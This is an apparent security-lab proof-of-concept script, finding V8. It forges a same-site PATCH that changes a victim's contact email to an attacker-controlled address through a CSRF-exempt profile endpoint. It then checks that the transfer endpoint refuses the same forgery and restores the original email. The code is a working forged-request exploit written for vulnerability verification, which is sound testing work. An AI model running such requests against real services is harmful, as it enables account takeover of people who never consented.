"""V8: CSRF on the profile update endpoint (the endpoint is exempt from the CSRF check).

The forged request is what a page on a same-site origin would send. The victim's session cookie is attached by the
browser and no token is sent. Money transfers are protected twice (CSRF check and transfer PIN), so a control request
to the transfer endpoint shows that the same forged request is refused there.
"""
import sys

from common import ATTACKER_SAME_SITE, Lab, json_of, login, require_server

TITLE = "CSRF on the profile update endpoint"
FORGED_EMAIL = "recovery@attacker.example"


def run() -> int:
    require_server()
    lab = Lab("V8", TITLE)

    victim, _ = login(lab, "shazil", label="login-victim-shazil")
    before = json_of(lab.send(victim, "GET", "/api/auth/me", "victim-profile-before")) or {}
    original_email = before.get("email", "")

    forged = lab.send(victim, "PATCH", "/api/profile", "forged-profile-update-without-csrf-token",
                      headers={"Origin": ATTACKER_SAME_SITE, "Referer": ATTACKER_SAME_SITE + "/"},
                      json_body={"email": FORGED_EMAIL})
    lab.check("forged profile update is accepted (200)", forged.status_code == 200, f"status {forged.status_code}")

    after = json_of(lab.send(victim, "GET", "/api/auth/me", "victim-profile-after")) or {}
    lab.check("victim's contact email is changed by the forged request", after.get("email") == FORGED_EMAIL,
              f"before {original_email!r}, after {after.get('email')!r}")

    control = lab.send(victim, "POST", "/api/transfers", "control-same-forged-request-on-transfer-endpoint",
                       headers={"Origin": ATTACKER_SAME_SITE, "Referer": ATTACKER_SAME_SITE + "/"},
                       json_body={"receiver_username": "umamah", "amount_paisa": 100, "pin": ""})
    lab.check("control: the transfer endpoint refuses the forged request (403)", control.status_code == 403,
              f"status {control.status_code}")

    # Put the original email back so the demo can be repeated.
    lab.send(victim, "PATCH", "/api/profile", "restore-victim-email", json_body={"email": original_email})

    return lab.finish("The profile endpoint uses a session authentication class that skips the CSRF check, so a "
                      "request from a same-site page changes the customer's contact email without a token.")


if __name__ == "__main__":
    sys.exit(run())
